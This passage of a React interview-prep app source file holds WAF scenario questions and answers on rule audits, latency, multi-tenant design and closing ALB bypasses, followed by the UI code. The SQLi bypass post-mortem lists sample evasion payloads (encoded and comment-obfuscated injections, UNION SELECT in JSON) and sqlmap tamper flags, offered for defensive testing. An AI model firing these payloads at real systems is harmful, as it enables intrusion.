   • Check Jira/tickets for any "WAF rule added for X incident" context
   • Check git history if rules were version-controlled (IaC)

PHASE 2: Categorize Rules (Week 2-3)
5. Sort into 4 buckets:
   BUCKET A — Core managed rules (OWASP, SQLi, XSS) → keep, document, done
   BUCKET B — Custom rules with clear purpose (IP blocks, rate limits) → document, validate
   BUCKET C — Custom rules with unclear purpose but still triggering → investigate carefully
   BUCKET D — Rules with zero activity for 6+ months → review for removal

PHASE 3: Safe Testing Strategy (Week 3-4)
6. For each BUCKET C/D rule — switch to COUNT mode individually:
   • One rule at a time
   • Monitor for 1 week — if blocking resumes, re-enable
   • If no real attack traffic detected in logs → candidate for removal

7. Never remove multiple rules simultaneously — one at a time
8. Maintain a rollback plan: every change in Terraform with a git tag

PHASE 4: Modernize (Month 2)
9. Migrate rules to Terraform (if not already):
   • Enables peer review via PR process
   • Audit trail in git history
   • Rollback = git revert

10. Replace redundant custom rules with managed rule groups where possible
    e.g., 15 custom SQLi rules → 1 AWSManagedRulesSQLiRuleSet

11. Set up WAF rule documentation standard:
    # Rule: BlockSQLiInSearch
    # Added: 2022-03-15  
    # Reason: SQLi attack targeting /search endpoint (INC-2341)
    # Owner: security-team
    # Review date: 2025-03-15

12. Present findings to management:
    • Rules audited: 200
    • Rules kept (active, documented): 120
    • Rules removed (zero activity, covered by managed rules): 80
    • Risk: all removals validated in COUNT mode first → zero production impact`,
                tags: ["L2", "Operations"],
            },
            {
                q: "SCENARIO: App team says WAF is adding 500ms latency to every API call. Their SLA is 200ms. You need to investigate and fix it. How do you approach this?",
                a: `500ms WAF overhead is catastrophic — normal WAF overhead should be <5ms. Something is fundamentally wrong.

STEP 1: Confirm WAF is the bottleneck (rule out other causes)
1. Measure latency at each layer:
   Client → CDN → WAF/LB → Backend → DB
   
   # ALB access logs (most useful)
   Fields: request_processing_time, target_processing_time, response_processing_time
   • request_processing_time = time from connection to WAF forwarding to backend
   • If request_processing_time is 500ms → WAF/LB is the issue
   • If target_processing_time is 500ms → backend is the issue

2. Test with WAF bypassed (if possible in non-prod):
   • Route a test request directly to ALB/backend bypassing WAF
   • If latency drops to <10ms → confirmed WAF is the problem

STEP 2: Diagnose WAF-side latency causes
3. Check WAF capacity units (WCU):
   aws wafv2 get-web-acl --name prod --scope REGIONAL
   → Look at: capacity field (current WCU used)
   → Default limit: 1500 WCU
   → If at 80%+ → rule evaluation is throttling
   → Fix: remove expensive rules, use managed groups (more efficient per WCU)

4. Check rule complexity:
   Most expensive rules (high WCU):
   • Regex pattern sets: each regex = 10 WCU
   • Large IP sets: 1 WCU per 1000 IPs (can add up)
   • Body inspection on large payloads: expensive
   • Chained AND/OR statements: multiply complexity

5. Check request body size:
   Is the app sending large JSON/XML bodies?
   AWS WAF inspects up to 8KB of body by default (16KB max)
   If body is 1MB: WAF truncates at 8KB — but the SSL termination + inspection still costs time

6. Check logging pipeline:
   Kinesis Firehose throttling → WAF waits for log ack → adds latency
   Fix: increase Firehose shard capacity, or use async logging

STEP 3: Fixes
7. WCU optimization:
   • Audit rules: consolidate 20 IP byte-match rules into 1 IP set rule
   • Replace custom regex rules with managed rule groups (AWS handles optimization)
   • Remove duplicate/redundant rules identified in audit

8. Request body inspection tuning:
   • Only inspect body on endpoints that need it (POST/PUT to /api/*)
   • Use scope_down_statement to limit body inspection
   rule { statement { managed_rule_group_statement {
     scope_down_statement {
       byte_match { search_string="POST"; field=method }
     }
   }}}

9. Regex optimization:
   • Complex regex = high WCU + slow matching
   • Replace regex with byte_match where possible (10x more efficient)
   • If regex needed: use anchors (^ $), avoid .* patterns

10. Consider WAF caching / shield:
    CloudFront + WAF: static assets don't hit WAF on cache hit
    Move WAF to CloudFront scope for globally cached content

STEP 4: Validate
11. After changes: measure again with ALB access logs
12. Target: request_processing_time < 5ms p99
13. Document before/after WCU and latency metrics for the post-mortem`,
                tags: ["L3", "Performance"],
            },
            {
                q: "SCENARIO: During a pentest, a consultant bypasses your AWS WAF and exploits an SQLi vulnerability in your app. The WAF had SQLi rules enabled. How do you do the post-mortem and prevent recurrence?",
                a: `A WAF bypass during a pentest is a critical finding — but also a valuable learning opportunity before a real attacker finds it.

IMMEDIATE: Get the Details
1. Request the pentest report with full details:
   • Exact payload used
   • Which endpoint was targeted
   • Which HTTP field carried the payload (URI, body, header, cookie)
   • What encoding/obfuscation was used
   • Which WAF rule should have caught it (and why it didn't)

ROOT CAUSE ANALYSIS:
2. Replay the attack in a test environment:
   curl or Burp Suite → send exact payload → observe WAF response
   Does WAF block it NOW? If yes → regression. If no → rule gap.

3. Common reasons WAF missed SQLi:
   
   A. Encoding bypass:
   Payload: %27%20OR%20%271%27%3D%271  (URL-encoded ' OR '1'='1)
   Fix: Add URL_DECODE text transformation before matching
   
   B. Double encoding:
   Payload: %2527 (double-encoded quote)
   Fix: Apply URL_DECODE twice in transformation chain
   
   C. Comment obfuscation:
   Payload: SE/**/LECT  or  UN/*!32302ION*/
   Fix: Managed SQLi rules handle this — check if managed rules were actually enabled
   
   D. JSON body not inspected:
   POST body: {"id": "1 UNION SELECT 1,2,3--"}
   WAF inspected URI but not JSON body
   Fix: Enable body inspection + ensure Content-Type JSON bodies are inspected
   
   E. Rule in COUNT mode:
   SQLi rule was set to count{} override instead of none{}
   Fix: Audit all managed rule group override actions

4. Check rule coverage gaps:
   Was AWSManagedRulesSQLiRuleSet enabled AND in blocking mode?
   Was there a scope_down_statement that accidentally excluded this endpoint?
   Was there a priority-0 ALLOW rule that short-circuited WAF evaluation?

FIXES:
5. Apply the specific fix for the bypass technique found
6. Add the exact payload as a custom rule (belt-and-suspenders):
   byte_match on the specific obfuscation pattern used
7. Stack text transformations:
   text_transformation { priority=1; type="URL_DECODE" }
   text_transformation { priority=2; type="LOWERCASE" }
   text_transformation { priority=3; type="HTML_ENTITY_DECODE" }

SYSTEMIC PREVENTION:
8. Add WAF bypass test cases to your standard test suite:
   • sqlmap with WAF evasion flags: --tamper=space2comment,charencode
   • Custom bypass payload list from pentest findings
   • Run before every WAF rule change

9. Implement defense-in-depth:
   WAF alone is not enough. App must also:
   • Use parameterized queries (ORM, prepared statements)
   • Input validation at application layer
   WAF = perimeter defense. App = last line of defense.

10. Regression test pipeline:
    Every time WAF rules change → automated bypass test suite runs
    If bypass test passes → block the deployment

11. Report to management: WAF bypass found, root cause, fix deployed, systemic controls added
    Frame it positively: pentest found it, not an attacker`,
                tags: ["L3", "Security"],
            },
            {
                q: "SCENARIO: Your company is acquiring a startup. You need to assess their WAF posture and integrate it into your existing WAF platform. What does your assessment and integration plan look like?",
                a: `M&A security integration is a senior-level responsibility. WAF posture assessment is a subset of a full security review.

PHASE 1: WAF Posture Assessment (Due Diligence — 2 weeks)
1. Discovery questions for the acquired company:
   • What WAF platform are they using? (Cloud-native, F5, NGINX, Cloudflare, Imperva)
   • How many apps are behind WAF? Which aren't?
   • Are rules documented? Stored in IaC (Terraform)?
   • What compliance certifications do they have? (SOC2, PCI, ISO 27001)
   • When was WAF last updated/reviewed?
   • Have they had any WAF-related incidents?

2. Technical assessment:
   A. Configuration audit:
      Export WAF config and review:
      • Are managed rules enabled and in BLOCK mode?
      • Are rate limits configured?
      • Is logging enabled and going to a SIEM?
      • Are SSL/TLS settings current? (No TLS 1.0/1.1)
   
   B. Gap analysis against your company standard:
      Create a comparison matrix:
      | Control | Your Standard | Acquired Co | Gap |
      | OWASP rules | Enabled+Blocking | Enabled+Detection | Medium |
      | Rate limiting | Yes | No | High |
      | Bot protection | Yes | No | High |
      | WAF logging | SIEM integrated | Local only | High |
   
   C. Run a basic web scan against their apps:
      ZAP baseline scan → see what vulnerabilities exist
      If scan finds SQLi/XSS → WAF not protecting effectively

3. Risk scoring: High/Medium/Low per app based on:
   • Data sensitivity (PII, payment data)
   • Internet exposure
   • Current WAF coverage
   • Found vulnerabilities

PHASE 2: Integration Planning (Weeks 3-6)
4. Decision: Migrate to your platform OR keep their existing?
   Factors:
   • Scale (5 apps → migrate; 200 apps → phase it)
   • Platform compatibility (both on AWS → easy; different clouds → complex)
   • Compliance deadlines
   • Resource availability

5. If migrating to your platform:
   • Follow your standard WAF migration runbook (phased, Detection first)
   • Prioritize apps with sensitive data first
   • Build their app profiles into your WAF policy templates

6. If keeping their platform temporarily:
   • Enforce minimum standards immediately:
     → Enable BLOCK mode on all existing rules
     → Enable logging → pipe to your SIEM
     → Add rate limiting on all auth endpoints
   • Set hard deadline for full migration (e.g., 6 months)

PHASE 3: Governance Integration
7. Add acquired apps to your WAF monitoring dashboard
8. Include in weekly WAF status reports to management
9. Enroll acquired team in your WAF runbook/SOP training
10. Set up quarterly WAF review cycle for new apps

DELIVERABLE:
Produce a WAF Integration Report:
• Executive summary: current posture, risk level, integration timeline
• Technical gap analysis table
• Remediation roadmap with owners and deadlines
• Cost estimate for any new WAF licenses/capacity needed`,
                tags: ["L3", "Architecture"],
            },
            {
                q: "SCENARIO: You need to design a WAF strategy for a SaaS platform that hosts 500 customer tenants, each with their own domain and security requirements. How do you architect this?",
                a: `Multi-tenant WAF is a senior architecture challenge. You need isolation, scalability, and customization without 500× the management overhead.

ARCHITECTURE APPROACH: Policy Hierarchy

Tier 1 — Platform-wide baseline (non-negotiable):
• Applied to ALL tenants, no exceptions
• OWASP Top 10 managed rules (SQLi, XSS, SSRF)
• Platform-level rate limiting (prevents one tenant DDoS-ing the platform)
• Bot reputation rules
• Geo-blocks required by compliance (OFAC-sanctioned countries)

Tier 2 — Tenant classification policies:
Group tenants by security profile:
• Standard: SMB tenants, lower risk
• Enhanced: Enterprise tenants, PCI/HIPAA requirements
• Custom: Large enterprise with specific security needs

Tier 3 — Tenant-specific rules (optional):
• Tenant requests IP allowlist for their admin portal
• Tenant requests geo-restriction to their country only
• Tenant has specific API endpoint that needs custom rate limit

AWS WAF IMPLEMENTATION:
1. Web ACL per tenant class (not per tenant — doesn't scale):
   web-acl-standard → all standard tenants
   web-acl-enhanced → all enterprise tenants
   web-acl-custom-<tenant_id> → large enterprise with custom needs

2. Use CloudFront + WAF:
   Each tenant domain → CloudFront distribution → WAF → ALB → Multi-tenant app
   WAF is applied at CloudFront scope (CLOUDFRONT scope, us-east-1)
   → One CloudFront distribution per tenant OR wildcard with Lambda@Edge for routing

3. Tenant-specific rules via Labels:
   AWS WAF label mechanism:
   • Tier 1 rules add labels to requests: awswaf:managed:sqli:detected
   • Tier 2/3 rules can then act on those labels
   • Tenant-specific overrides use label matching

TERRAFORM PATTERN (scalable):
module "tenant_waf" {
  for_each = var.enterprise_tenants   # only custom tenants
  source   = "./modules/tenant-waf"
  
  tenant_id       = each.key
  allowed_ips     = each.value.allowed_ips
  geo_restrictions = each.value.geo_restrictions
  rate_limit      = each.value.rate_limit
  base_web_acl_arn = aws_wafv2_web_acl.enhanced.arn
}

OPERATIONAL MODEL:
4. Self-service tenant controls (limited):
   Build an internal API/portal where tenants can:
   • Submit IP allowlist requests → your team reviews → applies via automation
   • Request geo-restriction → automated Terraform PR → peer review → deploy
   Never give tenants direct WAF console access

5. Tenant isolation in logging:
   WAF logs include tenant identifier (X-Tenant-ID header or CloudFront origin)
   Route logs per tenant to separate S3 prefix/log group
   → Tenants with compliance needs can access their own WAF logs

6. Monitoring per tenant:
   CloudWatch metric filter by tenant tag
   Alert when any tenant's block rate spikes (may indicate active attack on their users)

7. Scaling WAF WCU:
   AWS WAF default: 1500 WCU per Web ACL
   With 500 tenants → use Web ACL-per-class pattern (3-5 ACLs) not 500 ACLs

KEY DESIGN PRINCIPLES:
• Centralized baseline (you own it, tenants can't override)
• Tiered customization (limited self-service)
• Automation-first (Terraform modules, no manual rule changes)
• Tenant-aware logging (compliance requirement)
• Cost efficiency (WCU pooling across tenant classes)`,
                tags: ["L3", "Architecture"],
            },
            {
                q: "SCENARIO: You discover that an internal developer has been bypassing WAF by directly accessing the backend ALB endpoint (not going through CloudFront+WAF). How do you close this gap and prevent it?",
                a: `This is a WAF bypass via architecture gap — a common real-world issue. The fix requires both network controls and WAF header validation.

UNDERSTANDING THE GAP:
Architecture (broken):
  Internet → CloudFront → WAF → ALB ← Developer goes here directly!
  
The ALB has a public DNS name (e.g., prod-alb-123456.us-east-1.elb.amazonaws.com)
If ALB is publicly accessible, anyone who knows the ALB DNS can bypass WAF entirely.

THIS IS A CRITICAL FINDING — not just policy violation.
If a developer found this, an attacker could too.

FIX 1: Security Group Restriction (network layer)
• ALB Security Group should ONLY allow inbound from CloudFront IP ranges
• CloudFront publishes its IP ranges: https://ip-ranges.amazonaws.com/ip-ranges.json
   Filter: "service": "CLOUDFRONT"

Terraform:
resource "aws_security_group_rule" "alb_from_cloudfront" {
  type              = "ingress"
  from_port         = 443
  to_port           = 443
  protocol          = "tcp"
  security_group_id = aws_security_group.alb.id
  # Use AWS managed prefix list for CloudFront
  prefix_list_ids   = ["pl-xxxxxxxx"]  # com.amazonaws.global.cloudfront.origin-facing
}
// Remove all other inbound 443 rules from ALB SG

FIX 2: ALB Header Validation (defense in depth)
CloudFront → ALB: inject a secret custom header
CloudFront distribution: add custom header X-Origin-Verify: <secret-value>
ALB Listener rule: if X-Origin-Verify != <secret-value> → return 403

AWS ALB Listener Rule (Terraform):
resource "aws_lb_listener_rule" "verify_origin" {
  listener_arn = aws_lb_listener.https.arn
  priority     = 1
  action { type = "fixed-response"
    fixed_response { content_type="text/plain"; message_body="Forbidden"; status_code="403" }
  }
  condition {
    http_header {
      http_header_name = "X-Origin-Verify"
      values           = ["WRONG-VALUE-OR-MISSING"]
    }
  }
}
# Default rule (priority 100) allows traffic with correct header

FIX 3: WAF on ALB too (belt and suspenders)
Even with SG restriction, add WAF to ALB directly as secondary protection

FIX 4: Make ALB internal (if possible)
If all traffic legitimately comes through CloudFront:
→ Change ALB scheme from internet-facing to internal
→ Only reachable from within VPC/CloudFront

PREVENT RECURRENCE:
1. AWS Config Rule: alert if ALB SG allows 0.0.0.0/0 inbound on 443
2. AWS GuardDuty: monitor for direct ALB access attempts
3. Terraform policy (OPA/Sentinel): enforce SG rules in IaC pipeline
4. Developer awareness: add to onboarding that direct ALB access is policy violation
5. Add to quarterly WAF architecture review: verify all apps follow CloudFront→WAF→ALB pattern

INCIDENT HANDLING:
• Was this accidental (dev testing) or intentional (circumventing security)?
• Review ALB access logs for last 90 days — was anyone else using this bypass?
• If attacks came through direct ALB path → those bypassed WAF entirely → incident report needed`,
                tags: ["L3", "Security"],
            },
        ],
    },
];

const levelColors = { L1: "#22c55e", L2: "#f59e0b", L3: "#f87171" };
const levelLabels = { L1: "Beginner", L2: "Intermediate", L3: "Advanced" };

export default function WAFInterviewPrep() {
    const [activeCategory, setActiveCategory] = useState(categories[0].id);
    const [expandedQ, setExpandedQ] = useState(null);
    const [searchTerm, setSearchTerm] = useState("");
    const [levelFilter, setLevelFilter] = useState("ALL");
    const [bookmarks, setBookmarks] = useState({});
    const [showBookmarks, setShowBookmarks] = useState(false);
    const [answered, setAnswered] = useState({});
    const [revealedAnswers, setRevealedAnswers] = useState({});

    const toggleBookmark = (id) => setBookmarks(prev => ({ ...prev, [id]: !prev[id] }));
    const toggleAnswered = (id) => setAnswered(prev => ({ ...prev, [id]: !prev[id] }));
    const toggleReveal = (id) => setRevealedAnswers(prev => ({ ...prev, [id]: !prev[id] }));

    const allQuestions = categories.flatMap(c =>
        c.questions.map((q, i) => ({ ...q, catId: c.id, catLabel: c.label, catColor: c.color, id: `${c.id}-${i}` }))
    );

    const filteredQuestions = (() => {
        let pool = showBookmarks
            ? allQuestions.filter(q => bookmarks[q.id])
            : allQuestions.filter(q => q.catId === activeCategory);

        if (levelFilter !== "ALL") pool = pool.filter(q => q.tags.includes(levelFilter));
        if (searchTerm.trim()) {
            const s = searchTerm.toLowerCase();
            pool = pool.filter(q => q.q.toLowerCase().includes(s) || q.a.toLowerCase().includes(s));
        }
        return pool;
    })();

    const totalQ = allQuestions.length;
    const answeredCount = Object.values(answered).filter(Boolean).length;
    const bookmarkCount = Object.values(bookmarks).filter(Boolean).length;

    return (
        <div style={{ minHeight: "100vh", background: "#080c14", fontFamily: "'IBM Plex Mono', 'Fira Code', monospace", color: "#c9d1d9" }}>
            <style>{`
        @import url('https://fonts.googleapis.com/css2?family=IBM+Plex+Mono:wght@300;400;500;600;700&family=Bebas+Neue&display=swap');
        * { box-sizing: border-box; margin: 0; padding: 0; }
        ::-webkit-scrollbar { width: 3px; } ::-webkit-scrollbar-track { background: #080c14; } ::-webkit-scrollbar-thumb { background: #21262d; border-radius: 2px; }
        .cat-btn:hover { background: rgba(255,255,255,0.04) !important; }
        .q-card:hover { border-color: #30363d !important; }
        .bm-btn:hover { opacity: 1 !important; }
        .lvl-btn:hover { opacity: 1 !important; }
        @keyframes fadeUp { from{opacity:0;transform:translateY(12px)} to{opacity:1;transform:translateY(0)} }
        .fade-up { animation: fadeUp 0.25s ease forwards; }
        @keyframes scanline { 0%{transform:translateY(-100%)} 100%{transform:translateY(100vh)} }
        .answer-text { white-space: pre-wrap; line-height: 1.8; font-size: 13px; color: #8b949e; }
        .answer-text code { background: #161b22; padding: 1px 4px; border-radius: 3px; color: #79c0ff; font-size: 12px; }
        input:focus { outline: none; }
        .tag-chip { display: inline-block; padding: 2px 8px; border-radius: 3px; font-size: 10px; font-weight: 600; letter-spacing: 0.05em; margin-right: 4px; }
      `}</style>

            {/* Top Bar */}
            <div style={{ background: "#0d1117", borderBottom: "1px solid #21262d", padding: "16px 28px", display: "flex", alignItems: "center", justifyContent: "space-between", flexWrap: "wrap", gap: 12 }}>
                <div style={{ display: "flex", alignItems: "baseline", gap: 14 }}>
                    <span style={{ fontFamily: "Bebas Neue, sans-serif", fontSize: 28, letterSpacing: "0.1em", color: "#f0f6fc" }}>WAF INTERVIEW PREP</span>
                    <span style={{ fontSize: 11, color: "#484f58", letterSpacing: "0.05em" }}>// {totalQ} questions · {categories.length} modules</span>
                </div>

                {/* Progress */}
                <div style={{ display: "flex", alignItems: "center", gap: 20 }}>
                    <div style={{ textAlign: "center" }}>
                        <div style={{ fontSize: 18, fontWeight: 700, color: "#3fb950" }}>{answeredCount}</div>
                        <div style={{ fontSize: 10, color: "#484f58" }}>MASTERED</div>
                    </div>
                    <div style={{ width: 1, height: 32, background: "#21262d" }} />
                    <div style={{ textAlign: "center" }}>
                        <div style={{ fontSize: 18, fontWeight: 700, color: "#f0883e" }}>{bookmarkCount}</div>
                        <div style={{ fontSize: 10, color: "#484f58" }}>SAVED</div>
                    </div>
                    <div style={{ width: 1, height: 32, background: "#21262d" }} />
                    <div style={{ textAlign: "center" }}>
                        <div style={{ fontSize: 18, fontWeight: 700, color: "#58a6ff" }}>{Math.round((answeredCount / totalQ) * 100)}%</div>
                        <div style={{ fontSize: 10, color: "#484f58" }}>PROGRESS</div>
                    </div>
                    {/* Progress bar */}
                    <div style={{ width: 80, height: 4, background: "#21262d", borderRadius: 2, overflow: "hidden" }}>
                        <div style={{ width: `${(answeredCount / totalQ) * 100}%`, height: "100%", background: "linear-gradient(90deg, #238636, #3fb950)", transition: "width 0.4s ease" }} />
                    </div>
                </div>
            </div>

            <div style={{ display: "grid", gridTemplateColumns: "220px 1fr", minHeight: "calc(100vh - 73px)" }}>

                {/* Sidebar */}
                <div style={{ background: "#0d1117", borderRight: "1px solid #21262d", padding: "16px 0" }}>

                    {/* Search */}
                    <div style={{ padding: "0 12px 12px" }}>
                        <div style={{ display: "flex", alignItems: "center", gap: 8, background: "#161b22", border: "1px solid #21262d", borderRadius: 6, padding: "6px 10px" }}>
                            <span style={{ fontSize: 12, color: "#484f58" }}>⌕</span>
                            <input value={searchTerm} onChange={e => setSearchTerm(e.target.value)}
                                placeholder="search questions..."
                                style={{ background: "transparent", border: "none", color: "#c9d1d9", fontSize: 11, fontFamily: "inherit", width: "100%" }} />
                        </div>
                    </div>

                    {/* Level Filter */}
                    <div style={{ padding: "0 12px 16px", display: "flex", gap: 4 }}>
                        {["ALL", "L1", "L2", "L3"].map(l => (
                            <button key={l} className="lvl-btn"
                                onClick={() => setLevelFilter(l)}
                                style={{ flex: 1, padding: "4px 0", borderRadius: 4, border: "none", background: levelFilter === l ? "#21262d" : "transparent", color: levelFilter === l ? "#f0f6fc" : "#484f58", fontSize: 10, cursor: "pointer", fontFamily: "inherit", opacity: 0.8, transition: "all 0.15s" }}>
                                {l}
                            </button>
                        ))}
                    </div>

                    {/* Bookmarks toggle */}
                    <div style={{ padding: "0 12px 8px" }}>
                        <button onClick={() => { setShowBookmarks(!showBookmarks); setExpandedQ(null); }}
                            style={{ width: "100%", padding: "7px 10px", borderRadius: 6, border: `1px solid ${showBookmarks ? "#f0883e" : "#21262d"}`, background: showBookmarks ? "rgba(240,136,62,0.1)" : "transparent", color: showBookmarks ? "#f0883e" : "#484f58", fontSize: 11, cursor: "pointer", fontFamily: "inherit", textAlign: "left", display: "flex", justifyContent: "space-between" }}>
                            <span>🔖 Bookmarks</span>
                            <span>{bookmarkCount}</span>
                        </button>
                    </div>

                    <div style={{ height: 1, background: "#21262d", margin: "8px 0" }} />

                    {/* Categories */}
                    <div style={{ padding: "4px 0" }}>
                        {categories.map(cat => {
                            const isActive = !showBookmarks && activeCategory === cat.id;
                            const catAnswered = cat.questions.filter((q, i) => answered[`${cat.id}-${i}`]).length;
                            return (
                                <button key={cat.id} className="cat-btn"
                                    onClick={() => { setActiveCategory(cat.id); setShowBookmarks(false); setExpandedQ(null); }}
                                    style={{ width: "100%", textAlign: "left", padding: "9px 16px", border: "none", background: isActive ? "rgba(255,255,255,0.06)" : "transparent", cursor: "pointer", fontFamily: "inherit", display: "flex", alignItems: "center", gap: 10, borderLeft: `2px solid ${isActive ? cat.color : "transparent"}`, transition: "all 0.15s" }}>
                                    <span style={{ fontSize: 14 }}>{cat.icon}</span>
                                    <div style={{ flex: 1, minWidth: 0 }}>
                                        <div style={{ fontSize: 11, color: isActive ? "#f0f6fc" : "#8b949e", fontWeight: isActive ? 600 : 400, whiteSpace: "nowrap", overflow: "hidden", textOverflow: "ellipsis" }}>{cat.label}</div>
                                        <div style={{ fontSize: 10, color: "#484f58", marginTop: 1 }}>{catAnswered}/{cat.questions.length}</div>
                                    </div>
                                    <div style={{ width: 28, height: 2, background: "#21262d", borderRadius: 1, overflow: "hidden" }}>
                                        <div style={{ width: `${(catAnswered / cat.questions.length) * 100}%`, height: "100%", background: cat.color, transition: "width 0.3s" }} />
                                    </div>
                                </button>
                            );
                        })}
                    </div>

                    {/* Level legend */}
                    <div style={{ padding: "16px 12px 0", borderTop: "1px solid #21262d", marginTop: 8 }}>
                        <div style={{ fontSize: 10, color: "#484f58", marginBottom: 6 }}>DIFFICULTY</div>
                        {Object.entries(levelLabels).map(([k, v]) => (
                            <div key={k} style={{ display: "flex", alignItems: "center", gap: 6, marginBottom: 4 }}>
                                <div style={{ width: 6, height: 6, borderRadius: "50%", background: levelColors[k] }} />
                                <span style={{ fontSize: 10, color: "#484f58" }}>{k} — {v}</span>
                            </div>
                        ))}
                    </div>
                </div>

                {/* Main Content */}
                <div style={{ padding: "20px 28px", overflowY: "auto" }}>

                    {/* Header */}
                    {!showBookmarks ? (
                        <div style={{ marginBottom: 20, display: "flex", alignItems: "center", gap: 12 }}>
                            {(() => {
                                const cat = categories.find(c => c.id === activeCategory); return (
                                    <>
                                        <span style={{ fontSize: 24 }}>{cat?.icon}</span>
                                        <div>
                                            <div style={{ fontFamily: "Bebas Neue, sans-serif", fontSize: 22, letterSpacing: "0.08em", color: "#f0f6fc" }}>{cat?.label}</div>
                                            <div style={{ fontSize: 11, color: "#484f58" }}>{filteredQuestions.length} questions{levelFilter !== "ALL" ? ` · ${levelFilter} filter` : ""}{searchTerm ? ` · "${searchTerm}"` : ""}</div>
                                        </div>
                                    </>
                                );
                            })()}
                        </div>
                    ) : (
                        <div style={{ marginBottom: 20 }}>
                            <div style={{ fontFamily: "Bebas Neue, sans-serif", fontSize: 22, letterSpacing: "0.08em", color: "#f0883e" }}>🔖 BOOKMARKED QUESTIONS</div>
                            <div style={{ fontSize: 11, color: "#484f58" }}>{filteredQuestions.length} saved</div>
                        </div>
                    )}

                    {filteredQuestions.length === 0 && (
                        <div style={{ textAlign: "center", padding: "60px 0", color: "#484f58" }}>
                            <div style={{ fontSize: 32, marginBottom: 8 }}>∅</div>
                            <div style={{ fontSize: 13 }}>{showBookmarks ? "No bookmarks yet" : "No questions match filters"}</div>
                        </div>
                    )}

                    {/* Question Cards */}
                    <div style={{ display: "flex", flexDirection: "column", gap: 6 }}>
                        {filteredQuestions.map((q, idx) => {
                            const isExpanded = expandedQ === q.id;
                            const isAnswered = answered[q.id];
                            const isBookmarked = bookmarks[q.id];
                            const isRevealed = revealedAnswers[q.id];
                            const level = q.tags.find(t => t.startsWith("L"));

                            return (
                                <div key={q.id} className={`q-card fade-up`}
                                    style={{ border: `1px solid ${isExpanded ? "#30363d" : "#21262d"}`, borderRadius: 8, background: isAnswered ? "rgba(35,134,54,0.05)" : "#0d1117", transition: "all 0.2s", animationDelay: `${idx * 0.03}s` }}>

                                    {/* Question Row */}
                                    <div onClick={() => { setExpandedQ(isExpanded ? null : q.id); setRevealedAnswers(prev => ({ ...prev, [q.id]: false })); }}
                                        style={{ padding: "14px 16px", cursor: "pointer", display: "flex", alignItems: "flex-start", gap: 12 }}>

                                        {/* Number */}
                                        <div style={{ fontSize: 11, color: "#484f58", minWidth: 24, paddingTop: 1 }}>
                                            {String(idx + 1).padStart(2, "0")}
                                        </div>

                                        {/* Question text */}
                                        <div style={{ flex: 1 }}>
                                            <div style={{ fontSize: 13, color: isAnswered ? "#56d364" : "#c9d1d9", lineHeight: 1.5, fontWeight: 500, marginBottom: 6 }}>
                                                {q.q}
                                            </div>
                                            <div style={{ display: "flex", gap: 4, flexWrap: "wrap" }}>
                                                <span className="tag-chip" style={{ background: `${levelColors[level]}22`, color: levelColors[level], border: `1px solid ${levelColors[level]}44` }}>{level}</span>
                                                {q.tags.filter(t => !t.startsWith("L")).map(tag => {
                                                    const sc = { "Incident": { bg: "rgba(239,68,68,0.15)", color: "#f87171" }, "Architecture": { bg: "rgba(168,85,247,0.15)", color: "#c084fc" }, "Performance": { bg: "rgba(251,146,60,0.15)", color: "#fb923c" }, "Security": { bg: "rgba(234,179,8,0.15)", color: "#facc15" }, "Operations": { bg: "rgba(56,189,248,0.15)", color: "#38bdf8" } }[tag];
                                                    return <span key={tag} className="tag-chip" style={{ background: sc ? sc.bg : "#21262d", color: sc ? sc.color : "#484f58", border: sc ? `1px solid ${sc.color}44` : "none" }}>{tag}</span>;
                                                })}
                                                {showBookmarks && (
                                                    <span className="tag-chip" style={{ background: "#21262d", color: "#484f58" }}>{q.catLabel}</span>
                                                )}
                                            </div>
                                        </div>

                                        {/* Actions */}
                                        <div style={{ display: "flex", alignItems: "center", gap: 8, flexShrink: 0 }}>
                                            <button className="bm-btn" onClick={e => { e.stopPropagation(); toggleBookmark(q.id); }}
                                                style={{ background: "none", border: "none", cursor: "pointer", fontSize: 14, opacity: isBookmarked ? 1 : 0.3, transition: "opacity 0.2s" }}>
                                                {isBookmarked ? "🔖" : "🔖"}
                                            </button>
                                            <button className="bm-btn" onClick={e => { e.stopPropagation(); toggleAnswered(q.id); }}
                                                style={{ background: "none", border: `1px solid ${isAnswered ? "#238636" : "#30363d"}`, borderRadius: 4, cursor: "pointer", padding: "3px 8px", fontSize: 10, color: isAnswered ? "#3fb950" : "#484f58", fontFamily: "inherit", opacity: 0.8, transition: "all 0.2s" }}>
                                                {isAnswered ? "✓ DONE" : "MARK"}
                                            </button>
                                            <span style={{ fontSize: 11, color: "#484f58", minWidth: 14, textAlign: "center" }}>
                                                {isExpanded ? "▲" : "▼"}
                                            </span>
                                        </div>
                                    </div>

                                    {/* Answer Panel */}
                                    {isExpanded && (
                                        <div style={{ borderTop: "1px solid #21262d", padding: "16px" }}>
                                            {!isRevealed ? (
                                                <div style={{ textAlign: "center", padding: "20px 0" }}>
                                                    <div style={{ fontSize: 11, color: "#484f58", marginBottom: 12 }}>Think through your answer before revealing</div>
                                                    <button onClick={() => toggleReveal(q.id)}
                                                        style={{ padding: "8px 24px", borderRadius: 6, border: "1px solid #30363d", background: "#161b22", color: "#c9d1d9", fontSize: 12, cursor: "pointer", fontFamily: "inherit", letterSpacing: "0.05em" }}>
                                                        ◉ REVEAL ANSWER
                                                    </button>
                                                </div>
                                            ) : (
                                                <div>
                                                    <div style={{ display: "flex", alignItems: "center", gap: 8, marginBottom: 12 }}>
                                                        <div style={{ height: 1, flex: 1, background: "#21262d" }} />
                                                        <span style={{ fontSize: 10, color: "#484f58", letterSpacing: "0.1em" }}>ANSWER</span>
                                                        <div style={{ height: 1, flex: 1, background: "#21262d" }} />
                                                    </div>
                                                    <div className="answer-text">{q.a}</div>
                                                    <div style={{ marginTop: 14, display: "flex", justifyContent: "flex-end", gap: 8 }}>
                                                        <button onClick={() => toggleAnswered(q.id)}
                                                            style={{ padding: "6px 16px", borderRadius: 5, border: `1px solid ${isAnswered ? "#238636" : "#30363d"}`, background: isAnswered ? "rgba(35,134,54,0.15)" : "transparent", color: isAnswered ? "#3fb950" : "#484f58", fontSize: 11, cursor: "pointer", fontFamily: "inherit", transition: "all 0.2s" }}>
                                                            {isAnswered ? "✓ Marked as done" : "Mark as done"}
                                                        </button>
                                                    </div>
                                                </div>
                                            )}
                                        </div>
                                    )}
                                </div>
                            );
                        })}
                    </div>

                    {/* Bottom padding */}
                    <div style={{ height: 40 }} />
                </div>
            </div>
        </div>
    );
}